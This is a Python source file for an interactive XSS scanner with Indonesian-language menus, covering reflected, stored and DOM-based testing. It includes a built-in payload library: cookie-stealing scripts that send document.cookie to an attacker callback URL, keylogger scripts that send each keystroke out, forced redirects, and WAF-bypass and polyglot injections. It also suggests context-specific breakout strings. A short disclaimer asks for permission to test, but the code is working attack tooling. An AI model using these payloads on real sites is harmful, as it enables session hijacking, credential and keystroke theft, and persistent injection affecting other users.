import os
import time
import re
import json
import requests
from datetime import datetime
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from InquirerPy import inquirer
from InquirerPy.separator import Separator
from rich.console import Console
from rich.panel import Panel
from rich.text import Text
from rich.table import Table
from rich.align import Align
from rich import box
from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn
from rich.rule import Rule

console = Console()

# ================== WARNA ==================
G = "[bold green]"
Y = "[bold yellow]"
R = "[bold red]"
C = "[bold cyan]"
M = "[bold magenta]"
W = "[bold white]"
DIM = "[dim]"
RESET = "[/]"

# ================== ASCII BANNER (TERMUX-SAFE) ==================
ASCII_BANNER = r"""
 _  _ ___ ___   ___ ___  _  _   _   _  _
| || / __/ __| / __/ _ \| \| | /_\ | \| |
| __ \__ \__ \| (_| (_) | .` |/ _ \| .` |
|_||_|___/___/ \___\___/|_|\_/_/ \_\_|\_|
"""

SUBTITLE = "Advanced XSS Scanner v4.0 (Reflected / Stored / DOM)"

# ================== PAYLOAD LIST ==================
PAYLOADS = {
    "Basic Alert": {
        "use_callback": False,
        "use_redirect": False,
        "list": [
            "<script>alert(1)</script>",
            "<script>alert(document.domain)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<iframe src=javascript:alert(1)>",
            "<input autofocus onfocus=alert(1)>",
            "<select autofocus onfocus=alert(1)>",
            "<textarea autofocus onfocus=alert(1)>",
            "<marquee onstart=alert(1)>",
            "<details open ontoggle=alert(1)>",
            "<body onload=alert(1)>",
            "<video><source onerror=alert(1)>",
            "<audio src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "<math><mtext><table><mglyph><style><!--</style><img title=\"--><img src=1 onerror=alert(1)>\">",
        ],
    },
    "Cookie Stealer": {
        "use_callback": True,
        "use_redirect": False,
        "list": [
            "<script>fetch('{CB}?c='+document.cookie)</script>",
            "<script>new Image().src='{CB}?c='+document.cookie</script>",
            "<img src=x onerror=\"fetch('{CB}?c='+document.cookie)\">",
            "<svg onload=\"fetch('{CB}?c='+document.cookie)\">",
            "<script>var i=new Image();i.src='{CB}?c='+btoa(document.cookie)</script>",
            "<script>fetch('{CB}?c='+encodeURIComponent(document.cookie))</script>",
            "<script>document.location='{CB}?c='+document.cookie</script>",
            "<iframe src=\"javascript:fetch('{CB}?c='+document.cookie)\"></iframe>",
        ],
    },
    "Keylogger": {
        "use_callback": True,
        "use_redirect": False,
        "list": [
            "<script>document.onkeypress=function(e){fetch('{CB}?k='+e.key)}</script>",
            "<script>document.addEventListener('keydown',e=>fetch('{CB}?k='+e.key))</script>",
            "<img src=x onerror=\"document.onkeypress=function(e){new Image().src='{CB}?k='+e.key}\">",
            "<script>document.onkeydown=function(e){new Image().src='{CB}?k='+e.key}</script>",
            "<script>window.onkeydown=e=>fetch('{CB}?k='+e.key)</script>",
        ],
    },
    "Redirect": {
        "use_callback": False,
        "use_redirect": True,
        "list": [
            "<script>location.href='{RD}'</script>",
            "<meta http-equiv=refresh content=0;url={RD}>",
            "<script>window.location='{RD}'</script>",
            "<iframe src={RD} width=100% height=100%></iframe>",
            "<script>window.location.replace('{RD}')</script>",
            "<script>top.location='{RD}'</script>",
            "<body onload=\"window.location='{RD}'\">",
        ],
    },
    "Polyglot": {
        "use_callback": False,
        "use_redirect": False,
        "list": [
            "javascript:alert(1)//",
            "';alert(1);//",
            "\"><script>alert(1)</script>",
            "'-alert(1)-'",
            "\";alert(1);//",
            "</script><script>alert(1)</script>",
            "<script>alert`1`</script>",
            "<svg/onload=alert(1)>",
            "<img/src=x/onerror=alert(1)>",
            "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
            "\"><img src=x onerror=alert(1)>",
            "'><svg onload=alert(1)>",
        ],
    },
    "WAF bypass": {
        "use_callback": False,
        "use_redirect": False,
        "list": [
            "<scr<script>ipt>alert(1)</scr</script>ipt>",
            "<img src=x onerror=alert(1)//",
            "<svg onload=alert(1) //",
            "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
            "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
            "<script>\\u0061lert(1)</script>",
            "<body onload=&#97;&#108;&#101;&#114;&#116;(1)>",
            "<svg><script>alert&#40;1&#41;</script></svg>",
            "<math><mtext><script>alert(1)</script></mtext></math>",
            "<script>setTimeout('alert(1)',0)</script>",
            "<img src=x onerror=alert`1`>",
            "<svg onload=alert&lpar;1&rpar;>",
            "<script>eval('al'+'ert(1)')</script>",
            "\\x3cscript\\x3ealert(1)\\x3c/script\\x3e",
            "<img src=x onerror=alert(/1/)>",
            "<script>alert(1)<!--</script>",
            "<details open ontoggle=alert(1)>",
        ],
    },
}

SMART_CATEGORIES = ["Basic Alert", "Polyglot", "WAF bypass"]


# ================== UTIL ==================
def clear():
    os.system("cls" if os.name == "nt" else "clear")


def build_payload(payload: str, callback: str = "", redirect: str = "") -> str:
    p = payload
    if callback:
        p = p.replace("{CB}", callback.rstrip("/"))
    if redirect:
        p = p.replace("{RD}", redirect)
    return p


def show_banner():
    banner_text = Text(ASCII_BANNER, style="bold cyan", justify="center")
    subtitle = Text(SUBTITLE, style="bold magenta", justify="center")
    panel = Panel(
        Align.center(banner_text + subtitle),
        border_style="bold cyan",
        box=box.ASCII,
        padding=(0, 1),
        title="[bold yellow]XSS SCANNER[/]",
        subtitle="[dim]v4.0 - Made By Ken[/]",
    )
    console.print(panel)


def show_time():
    waktu = datetime.now().strftime("%A, %d %B %Y  |  %H:%M:%S")
    text = Text(f"[TIME] {waktu}", justify="center", style="bold white")
    console.print(Panel(text, border_style="bold yellow", box=box.ASCII))


def show_warning():
    peringatan = Text.from_markup(
        "[bold red]!! PERINGATAN !![/]\n\n"
        "[white]Jangan gunakan tool ini pada website publik tanpa izin.[/]\n"
        "[white]Gunakan hanya untuk lab sendiri atau target yang[/]\n"
        "[white]kamu memiliki izin tertulis untuk mengujinya.[/]\n"
        "[white]Kami tidak bertanggung jawab atas segala[/]\n"
        "[white]penyalahgunaan yang kamu lakukan.[/]",
        justify="center",
    )
    console.print(
        Panel(
            peringatan,
            title="[bold red]!! PERINGATAN !![/]",
            border_style="bold red",
            box=box.ASCII,
            padding=(1, 2),
        )
    )


def confirm_consent() -> bool:
    return inquirer.confirm(
        message="Apakah kamu memahami peringatan di atas?",
        default=False,
    ).execute()


def show_menu():
    table = Table(
        title="[bold green]KATEGORI PAYLOAD TERSEDIA[/]",
        box=box.ASCII,
        border_style="bold green",
        title_style="bold green",
        header_style="bold cyan",
    )
    table.add_column("No", justify="center", style="bold yellow", width=4)
    table.add_column("Jenis Payload", style="bold white")
    table.add_column("Jumlah", justify="center", style="bold magenta", width=8)
    table.add_column("Butuh", justify="center", style="bold yellow", width=8)

    for i, (name, data) in enumerate(PAYLOADS.items(), 1):
        need = []
        if data["use_callback"]:
            need.append("CB")
        if data["use_redirect"]:
            need.append("RD")
        table.add_row(str(i), name, str(len(data["list"])), ",".join(need) or "-")

    console.print(table)
    console.print(f"{DIM}CB = Callback URL | RD = Redirect URL[/]\n")


# ================== CONTEXT ANALYZER (Reflected) ==================
def analyze_context(html: str, payload: str) -> str:
    """Deteksi konteks refleksi payload di dalam HTML."""
    idx = html.find(payload)
    if idx == -1:
        return "Not Found"

    before = html[max(0, idx - 200):idx]

    # cek apakah di dalam <script>...</script>
    last_script_open = before.rfind("<script")
    last_script_close = before.rfind("</script>")
    if last_script_open > last_script_close:
        # di dalam script block
        # cek apakah di dalam string JS
        snippet = before[last_script_open:]
        # hitung quote terakhir
        last_single = snippet.rfind("'")
        last_double = snippet.rfind('"')
        if last_single > last_double and last_single != -1:
            return "JS String (single-quote)"
        if last_double > last_single and last_double != -1:
            return "JS String (double-quote)"
        return "Script Block"

    # cek apakah di dalam atribut HTML
    last_tag_open = before.rfind("<")
    last_tag_close = before.rfind(">")
    if last_tag_open > last_tag_close:
        # di dalam tag
        tag_snippet = before[last_tag_open:]
        # cek quote
        last_single = tag_snippet.rfind("'")
        last_double = tag_snippet.rfind('"')
        if last_single > last_double and last_single != -1:
            return "HTML Attribute (single-quote)"
        if last_double > last_single and last_double != -1:
            return "HTML Attribute (double-quote)"
        return "Inside Tag (no quote)"

    return "HTML Body"


def suggest_breakout(context: str) -> str:
    """Rekomendasi payload breakout berdasarkan konteks."""
    if "HTML Body" in context:
        return "<script>alert(1)</script> atau <img src=x onerror=alert(1)>"
    if "Attribute (double-quote)" in context:
        return '"><script>alert(1)</script>  atau  "><img src=x onerror=alert(1)>'
    if "Attribute (single-quote)" in context:
        return "'><script>alert(1)</script>  atau  '><img src=x onerror=alert(1)>"
    if "JS String (single-quote)" in context:
        return "';alert(1);//  atau  '-alert(1)-'"
    if "JS String (double-quote)" in context:
        return '";alert(1);//  atau  "-alert(1)-"'
    if "Script Block" in context:
        return "</script><script>alert(1)</script>  atau  alert(1)"
    if "Inside Tag" in context:
        return " onmouseover=alert(1) x=  atau  autofocus onfocus=alert(1)"
    return "Sesuaikan manual"


# ================== SCANNER ==================
def http_request(url, method="GET", param=None, payload=None, cookie="", extra_headers=None):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    }
    if cookie:
        headers["Cookie"] = cookie
    if extra_headers:
        headers.update(extra_headers)

    try:
        if method.upper() == "POST":
            r = requests.post(url, data={param: payload} if param else {}, headers=headers, timeout=15)
        else:
            r = requests.get(url, params={param: payload} if param else {}, headers=headers, timeout=15)
        return r
    except requests.exceptions.RequestException as e:
        return None


def scan_reflected(url, param, payload, cookie="", method="GET"):
    result = {
        "payload": payload,
        "status_code": None,
        "reflected": False,
        "context": "Not Found",
        "breakout": "-",
        "error": None,
    }
    try:
        if method.upper() == "POST":
            r = requests.post(url, data={param: payload}, timeout=15,
                              headers={"User-Agent": "Mozilla/5.0", "Cookie": cookie} if cookie else {"User-Agent": "Mozilla/5.0"})
        else:
            r = requests.get(url, params={param: payload}, timeout=15,
                             headers={"User-Agent": "Mozilla/5.0", "Cookie": cookie} if cookie else {"User-Agent": "Mozilla/5.0"})
        result["status_code"] = r.status_code
        result["reflected"] = payload in r.text
        if result["reflected"]:
            result["context"] = analyze_context(r.text, payload)
            result["breakout"] = suggest_breakout(result["context"])
    except requests.exceptions.RequestException as e:
        result["error"] = str(e)
    return result


def scan_stored(submit_url, submit_param, trigger_url, payload, cookie="", method="POST"):
    """Submit payload lalu GET trigger URL untuk cek stored."""
    result = {
        "payload": payload,
        "submit_status": None,
        "trigger_status": None,
        "stored": False,
        "context": "Not Found",
        "error": None,
    }
    try:
        headers = {"User-Agent": "Mozilla/5.0"}
        if cookie:
            headers["Cookie"] = cookie

        # Step 1: submit
        if method.upper() == "POST":
            r1 = requests.post(submit_url, data={submit_param: payload}, headers=headers, timeout=15)
        else:
            r1 = requests.get(submit_url, params={submit_param: payload}, headers=headers, timeout=15)
        result["submit_status"] = r1.status_code

        # Step 2: trigger
        time.sleep(1)
        r2 = requests.get(trigger_url, headers=headers, timeout=15)
        result["trigger_status"] = r2.status_code
        result["stored"] = payload in r2.text
        if result["stored"]:
            result["context"] = analyze_context(r2.text, payload)
    except requests.exceptions.RequestException as e:
        result["error"] = str(e)
    return result


# ================== DOM XSS (PLAYWRIGHT OPTIONAL) ==================
def check_playwright():
    try:
        import playwright
        from playwright.sync_api import sync_playwright
        return True
    except ImportError:
        return False


def scan_dom_xss(url, param, payload, cookie=""):
    """Deteksi DOM XSS pakai Playwright. Return dict hasil."""
    result = {
        "payload": payload,
        "alert_triggered": False,
        "console_errors": [],
        "error": None,
    }
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        result["error"] = "Playwright not installed"
        return result

    alerts = []
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            context = browser.new_context()

            if cookie:
                # parse cookie sederhana: name=value; name2=value2
                cookies = []
                for part in cookie.split(";"):
                    if "=" in part:
                        name, val = part.strip().split("=", 1)
                        domain = urlparse(url).hostname
                        cookies.append({"name": name, "value": val, "domain": domain, "path": "/"})
                if cookies:
                    try:
                        context.add_cookies(cookies)
                    except Exception:
                        pass

            page = context.new_page()

            # Listener alert
            def on_dialog(dialog):
                alerts.append(dialog.message)
                try:
                    dialog.dismiss()
                except Exception:
                    pass

            page.on("dialog", on_dialog)

            # console errors
            def on_console(msg):
                if msg.type == "error":
                    result["console_errors"].append(msg.text)

            page.on("console", on_console)

            # Bangun URL dengan payload di param + fragment
            parsed = urlparse(url)
            qs = parse_qs(parsed.query)
            qs[param] = [payload]
            new_qs = urlencode(qs, doseq=True)
            test_url = urlunparse(parsed._replace(query=new_qs, fragment=payload))

            try:
                page.goto(test_url, timeout=15000, wait_until="domcontentloaded")
                page.wait_for_timeout(2000)  # tunggu 2 detik
            except Exception as e:
                result["error"] = str(e)

            browser.close()

        result["alert_triggered"] = len(alerts) > 0
        result["alerts"] = alerts
    except Exception as e:
        result["error"] = str(e)

    return result


# ================== RENDER RESULTS ==================
def render_reflected_results(results, url, param):
    table = Table(
        title="[bold green]HASIL REFLECTED XSS[/]",
        box=box.ASCII,
        border_style="bold green",
        header_style="bold cyan",
        show_lines=True,
    )
    table.add_column("Payload", style="white", overflow="fold", max_width=35)
    table.add_column("HTTP", justify="center", width=5)
    table.add_column("Reflect", justify="center", width=8)
    table.add_column("Context", style="cyan", max_width=22)
    table.add_column("Hasil", justify="center", width=8)

    vuln_count = 0
    for r in results:
        if r["error"]:
            table.add_row(r["payload"], f"{R}ERR[/]", f"{R}-[/]", "-", f"{R}ERROR[/]")
            continue
        reflected = f"{G}YES[/]" if r["reflected"] else f"{R}NO[/]"
        if r["reflected"]:
            verdict = f"{Y}REFLECT[/]"
            vuln_count += 1
        else:
            verdict = f"{G}SAFE[/]"
        ctx = r["context"][:22] if r["reflected"] else "-"
        table.add_row(r["payload"][:35], f"{G}{r['status_code']}[/]", reflected, ctx, verdict)

    console.print(table)
    console.print()

    # Detail breakout untuk yang reflected
    reflected_items = [r for r in results if r["reflected"]]
    if reflected_items:
        detail = Text.from_markup("[bold yellow]DETAIL BREAKOUT PAYLOAD YANG REFLECTED:[/]\n\n")
        for r in reflected_items[:5]:
            detail.append(f"[cyan]Payload:[/] {r['payload'][:60]}\n", style="")
            detail.append(f"[magenta]Context:[/] {r['context']}\n", style="")
            detail.append(f"[green]Saran breakout:[/] {r['breakout']}\n\n", style="")
        console.print(Panel(detail, border_style="bold yellow", box=box.ASCII,
                            title="[bold yellow]BREAKOUT GUIDE[/]"))

    if vuln_count > 0:
        summary = Text.from_markup(
            f"[bold red]!! {vuln_count}/{len(results)} payload REFLECTED !![/]\n"
            f"[white]Target:[/] [cyan]{url}[/]  |  [white]Param:[/] [yellow]{param}[/]\n\n"
            f"[dim]Reflected belum tentu executable. Cek konteks & breakout di atas.[/]"
        )
        console.print(Panel(summary, border_style="bold red", box=box.ASCII,
                            title="[bold red]VULNERABLE (Reflected)[/]"))
    else:
        console.print(Panel(
            Text.from_markup(
                f"[bold green]Tidak ada payload reflected.[/]\n"
                f"[white]Target:[/] [cyan]{url}[/]  |  [white]Param:[/] [yellow]{param}[/]"
            ),
            border_style="bold green", box=box.ASCII, title="[bold green]SAFE[/]"
        ))


def render_stored_results(results, submit_url, trigger_url):
    table = Table(
        title="[bold green]HASIL STORED XSS[/]",
        box=box.ASCII,
        border_style="bold green",
        header_style="bold cyan",
        show_lines=True,
    )
    table.add_column("Payload", style="white", overflow="fold", max_width=40)
    table.add_column("Submit", justify="center", width=7)
    table.add_column("Trigger", justify="center", width=8)
    table.add_column("Stored", justify="center", width=8)
    table.add_column("Context", style="cyan", max_width=20)

    vuln_count = 0
    for r in results:
        if r["error"]:
            table.add_row(r["payload"][:40], f"{R}ERR[/]", "-", f"{R}-[/]", "-")
            continue
        stored = f"{R}YES[/]" if r["stored"] else f"{G}NO[/]"
        if r["stored"]:
            vuln_count += 1
        ctx = r["context"][:20] if r["stored"] else "-"
        table.add_row(r["payload"][:40], f"{G}{r['submit_status']}[/]",
                      f"{G}{r['trigger_status']}[/]", stored, ctx)

    console.print(table)
    console.print()

    if vuln_count > 0:
        console.print(Panel(
            Text.from_markup(
                f"[bold red]!! {vuln_count}/{len(results)} payload STORED & REFLECTED !![/]\n"
                f"[white]Submit:[/] [cyan]{submit_url}[/]\n"
                f"[white]Trigger:[/] [cyan]{trigger_url}[/]"
            ),
            border_style="bold red", box=box.ASCII, title="[bold red]STORED XSS DETECTED[/]"
        ))
    else:
        console.print(Panel(
            Text.from_markup(
                f"[bold green]Tidak ada payload terdeteksi stored.[/]\n"
                f"[white]Submit:[/] [cyan]{submit_url}[/]\n"
                f"[white]Trigger:[/] [cyan]{trigger_url}[/]\n\n"
                f"[dim]Catatan: kalau aplikasi pakai rendering dinamis (JS), "
                f"mungkin butuh Playwright untuk konfirmasi.[/]"
            ),
            border_style="bold green", box=box.ASCII, title="[bold green]SAFE[/]"
        ))


def render_dom_results(results, url):
    table = Table(
        title="[bold green]HASIL DOM XSS[/]",
        box=box.ASCII,
        border_style="bold green",
        header_style="bold cyan",
        show_lines=True,
    )
    table.add_column("Payload", style="white", overflow="fold", max_width=40)
    table.add_column("Alert", justify="center", width=8)
    table.add_column("Console Err", justify="center", width=12)
    table.add_column("Status", justify="center", width=10)

    vuln_count = 0
    for r in results:
        if r.get("error") and "not installed" in str(r.get("error")).lower():
            table.add_row(r["payload"][:40], "-", "-", f"{Y}SKIP[/]")
            continue
        if r.get("error"):
            table.add_row(r["payload"][:40], "-", "-", f"{R}ERR[/]")
            continue
        alert = f"{R}YES[/]" if r["alert_triggered"] else f"{G}NO[/]"
        err_count = len(r.get("console_errors", []))
        err_disp = f"{Y}{err_count}[/]" if err_count else f"{G}0[/]"
        if r["alert_triggered"]:
            verdict = f"{R}VULN[/]"
            vuln_count += 1
        else:
            verdict = f"{G}SAFE[/]"
        table.add_row(r["payload"][:40], alert, err_disp, verdict)

    console.print(table)
    console.print()

    if vuln_count > 0:
        console.print(Panel(
            Text.from_markup(
                f"[bold red]!! {vuln_count}/{len(results)} payload trigger alert() !![/]\n"
                f"[white]Target:[/] [cyan]{url}[/]\n\n"
                f"[dim]Alert triggered = DOM XSS confirmed (payload dieksekusi di browser).[/]"
            ),
            border_style="bold red", box=box.ASCII, title="[bold red]DOM XSS DETECTED[/]"
        ))
    else:
        console.print(Panel(
            Text.from_markup(
                f"[bold green]Tidak ada alert() terdeteksi.[/]\n"
                f"[white]Target:[/] [cyan]{url}[/]"
            ),
            border_style="bold green", box=box.ASCII, title="[bold green]SAFE[/]"
        ))


# ================== MENU FUNCTIONS ==================
def choose_payloads(categories):
    """Helper untuk pilih payload dari beberapa kategori."""
    all_choices = []
    for cat in categories:
        for p in PAYLOADS[cat]["list"]:
            all_choices.append({"name": f"[{cat}] {p[:60]}", "value": (cat, p)})
    all_choices.append(Separator())
    all_choices.append({"name": "SMART MODE (semua payload Basic+Polyglot+WAF)", "value": ("__smart__", "__smart__")})

    picked = inquirer.checkbox(
        message="Pilih payload (space=pilih, enter=lanjut):",
        choices=all_choices,
        qmark=">>",
        instruction="(space pilih, Enter lanjut)",
    ).execute()

    if ("__smart__", "__smart__") in picked:
        result = []
        for cat in SMART_CATEGORIES:
            for p in PAYLOADS[cat]["list"]:
                result.append((cat, p))
        return result

    return picked


def get_callback_redirect(categories):
    need_cb = any(PAYLOADS[c]["use_callback"] for c in categories)
    need_rd = any(PAYLOADS[c]["use_redirect"] for c in categories)
    cb, rd = "", ""
    if need_cb:
        console.print(f"{Y}[i]{RESET} Butuh [bold cyan]Callback URL[/] (mis. https://webhook.site/abc)")
        cb = inquirer.text(
            message="Callback URL:", qmark=">>",
            validate=lambda x: x.startswith("http"),
            invalid_message="URL harus diawali http:// atau https://",
        ).execute()
    if need_rd:
        console.print(f"{Y}[i]{RESET} Butuh [bold cyan]Redirect URL[/] (mis. https://google.com)")
        rd = inquirer.text(
            message="Redirect URL:", qmark=">>", default="https://google.com",
            validate=lambda x: x.startswith("http"),
        ).execute()
    return cb, rd


# ================== MODE: REFLECTED ==================
def run_reflected():
    console.print(Rule("[bold cyan]REFLECTED XSS SCANNER[/]", style="cyan"))

    url = inquirer.text(
        message="URL target:", qmark=">>",
        validate=lambda x: x.startswith("http"),
        invalid_message="URL harus diawali http:// atau https://",
    ).execute()

    method = inquirer.select(message="Metode request:", choices=["GET", "POST"], qmark=">>").execute()
    cookie = inquirer.text(message="Cookie (opsional):", qmark=">>", default="").execute()

    # parameter
    parsed = urlparse(url)
    existing = list(parse_qs(parsed.query).keys())
    if existing:
        choice = inquirer.select(
            message="Pilih parameter:", choices=existing + ["Ketik manual"], qmark=">>"
        ).execute()
        param = choice if choice != "Ketik manual" else inquirer.text(message="Nama param:", qmark=">>").execute()
    else:
        param = inquirer.text(message="Nama parameter:", qmark=">>", validate=lambda x: len(x) > 0).execute()

    kategori = inquirer.select(
        message="Pilih kategori payload:", choices=list(PAYLOADS.keys()), qmark=">>"
    ).execute()

    cb, rd = get_callback_redirect([kategori])
    picked = choose_payloads([kategori])

    if not picked:
        console.print(f"{R}[!] Tidak ada payload.[/]")
        return

    console.print(Rule("[bold green]MEMINDAI REFLECTED XSS[/]", style="green"))
    results = []
    with Progress(
        SpinnerColumn(style="cyan"),
        TextColumn("[bold white]{task.description}"),
        BarColumn(bar_width=25, style="cyan", complete_style="green"),
        TextColumn("[bold yellow]{task.percentage:>3.0f}%[/]"),
        console=console,
    ) as progress:
        task = progress.add_task("Menguji...", total=len(picked))
        for i, (cat, raw_p) in enumerate(picked, 1):
            built = build_payload(raw_p, cb, rd)
            progress.update(task, description=f"[{i}/{len(picked)}] {cat}: {built[:35]}...")
            res = scan_reflected(url, param, built, cookie=cookie, method=method)
            res["category"] = cat
            results.append(res)
            progress.advance(task)

    console.print()
    render_reflected_results(results, url, param)

# ================== MODE: STORED ==================
def run_stored():
    console.print(Rule("[bold magenta]STORED XSS SCANNER[/]", style="magenta"))
    console.print(
        f"{DIM}Flow: Submit payload ke form/endpoint, lalu GET halaman trigger untuk cek stored.[/]\n"
    )

    submit_url = inquirer.text(
        message="Submit URL (endpoint yang menyimpan data):", qmark=">>",
        validate=lambda x: x.startswith("http"),
    ).execute()

    submit_method = inquirer.select(
        message="Submit method:", choices=["POST", "GET"], qmark=">>"
    ).execute()

    submit_param = inquirer.text(
        message="Nama field/param submit:", qmark=">>", validate=lambda x: len(x) > 0
    ).execute()

    trigger_url = inquirer.text(
        message="Trigger URL (halaman yang menampilkan data):", qmark=">>",
        validate=lambda x: x.startswith("http"),
    ).execute()

    cookie = inquirer.text(message="Cookie (opsional, untuk session):", qmark=">>", default="").execute()

    kategori = inquirer.select(
        message="Pilih kategori payload:", choices=list(PAYLOADS.keys()), qmark=">>"
    ).execute()

    cb, rd = get_callback_redirect([kategori])
    picked = choose_payloads([kategori])

    if not picked:
        console.print(f"{R}[!] Tidak ada payload.[/]")
        return

    console.print(Rule("[bold green]MEMINDAI STORED XSS[/]", style="green"))
    results = []
    with Progress(
        SpinnerColumn(style="cyan"),
        TextColumn("[bold white]{task.description}"),
        BarColumn(bar_width=25, style="cyan", complete_style="green"),
        TextColumn("[bold yellow]{task.percentage:>3.0f}%[/]"),
        console=console,
    ) as progress:
        task = progress.add_task("Submit + trigger...", total=len(picked))
        for i, (cat, raw_p) in enumerate(picked, 1):
            built = build_payload(raw_p, cb, rd)
            progress.update(task, description=f"[{i}/{len(picked)}] Submit {built[:30]}...")
            res = scan_stored(submit_url, submit_param, trigger_url, built,
                              cookie=cookie, method=submit_method)
            res["category"] = cat
            results.append(res)
            progress.advance(task)

    console.print()
    render_stored_results(results, submit_url, trigger_url)


# ================== MODE: DOM ==================
def run_dom():
    console.print(Rule("[bold yellow]DOM XSS SCANNER (Playwright)[/]", style="yellow"))

    if not check_playwright():
        console.print(Panel(
            Text.from_markup(
                "[bold red]Playwright belum terinstall![/]\n\n"
                "[white]DOM XSS butuh browser automation untuk eksekusi JavaScript.[/]\n"
                "[white]Install dengan:[/]\n\n"
                "[bold cyan]pip install playwright[/]\n"
                "[bold cyan]python -m playwright install chromium[/]\n\n"
                "[dim]Catatan: di Termux, install chromium bisa berat. "
                "Kalau gagal, jalankan tool ini di PC/VPS untuk mode DOM.[/]"
            ),
            border_style="bold red", box=box.ASCII, title="[bold red]PLAYWRIGHT REQUIRED[/]"
        ))
        return

    url = inquirer.text(
        message="URL target (DOM XSS):", qmark=">>",
        validate=lambda x: x.startswith("http"),
    ).execute()

    param = inquirer.text(
        message="Nama parameter (juga dipakai di #fragment):", qmark=">>",
        validate=lambda x: len(x) > 0,
    ).execute()

    cookie = inquirer.text(message="Cookie (opsional):", qmark=">>", default="").execute()

    kategori = inquirer.select(
        message="Pilih kategori payload:", choices=list(PAYLOADS.keys()), qmark=">>"
    ).execute()

    cb, rd = get_callback_redirect([kategori])
    picked = choose_payloads([kategori])

    if not picked:
        console.print(f"{R}[!] Tidak ada payload.[/]")
        return

    console.print(
        f"{Y}[i]{RESET} Setiap payload akan dibuka di browser headless, "
        f"ditunggu 2 detik, cek alert() & console error."
    )
    console.print(Rule("[bold green]MEMINDAI DOM XSS[/]", style="green"))

    results = []
    with Progress(
        SpinnerColumn(style="cyan"),
        TextColumn("[bold white]{task.description}"),
        BarColumn(bar_width=25, style="cyan", complete_style="green"),
        TextColumn("[bold yellow]{task.percentage:>3.0f}%[/]"),
        console=console,
    ) as progress:
        task = progress.add_task("Testing DOM...", total=len(picked))
        for i, (cat, raw_p) in enumerate(picked, 1):
            built = build_payload(raw_p, cb, rd)
            progress.update(task, description=f"[{i}/{len(picked)}] {cat}: {built[:35]}...")
            res = scan_dom_xss(url, param, built, cookie=cookie)
            res["payload"] = built
            res["category"] = cat
            results.append(res)
            progress.advance(task)

    console.print()
    render_dom_results(results, url)


# ================== MAIN MENU ==================
def scan_menu():
    while True:
        clear()
        show_banner()
        choice = inquirer.select(
            message="Pilih jenis XSS yang mau diuji:",
            choices=[
                {"name": "1. Reflected XSS  (kirim payload, cek refleksi + konteks)", "value": "reflected"},
                {"name": "2. Stored XSS     (submit + trigger, cek tersimpan)", "value": "stored"},
                {"name": "3. DOM XSS        (Playwright, cek alert di browser)", "value": "dom"},
                {"name": "4. Kembali ke menu utama", "value": "back"},
            ],
            qmark=">>",
        ).execute()

        if choice == "reflected":
            run_reflected()
        elif choice == "stored":
            run_stored()
        elif choice == "dom":
            run_dom()
        else:
            break

        console.print()
        inquirer.text(message="Tekan Enter untuk kembali...", qmark=">>").execute()


# ================== MAIN ==================
def main():
    clear()
    show_banner()
    show_time()
    show_warning()

    if not confirm_consent():
        console.print(f"\n{R}Kamu menolak peringatan. Keluar...[/]")
        time.sleep(1.5)
        return

    while True:
        clear()
        show_banner()
        show_menu()

        choice = inquirer.select(
            message="Pilih menu:",
            choices=[
                {"name": "Mulai Scan XSS", "value": "scan"},
                {"name": "Tentang Tool", "value": "about"},
                {"name": "Keluar", "value": "exit"},
            ],
            qmark=">>",
        ).execute()

        if choice == "scan":
            console.print()
            scan_menu()
        elif choice == "about":
            about = Text.from_markup(
                "[bold cyan]XSS Scanner v4.0[/]\n\n"
                "[white]Scanner XSS dengan 3 mode:[/]\n\n"
                "[bold yellow]1. Reflected[/]\n"
                "  Kirim payload, cek refleksi + analisis konteks HTML/JS.\n"
                "  Diberi saran breakout sesuai konteks.\n\n"
                "[bold yellow]2. Stored[/]\n"
                "  Submit payload ke endpoint, lalu GET trigger URL.\n"
                "  Cek apakah payload tersimpan & ditampilkan.\n\n"
                "[bold yellow]3. DOM[/]\n"
                "  Pakai Playwright (browser headless).\n"
                "  Buka URL dengan payload di param + #fragment.\n"
                "  Deteksi alert() & console error.\n"
                "  Butuh: pip install playwright && python -m playwright install chromium\n\n"
                "[bold red]Gunakan secara bertanggung jawab![/]"
            )
            console.print(Panel(about, title="[bold cyan]ABOUT[/]",
                                border_style="bold cyan", box=box.ASCII, padding=(1, 2)))
            inquirer.text(message="Tekan Enter untuk kembali...", qmark=">>").execute()
        else:
            console.print(f"\n{C}Sampai jumpa![/]")
            time.sleep(1)
            break


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        console.print(f"\n{R}Dibatalkan oleh user.[/]")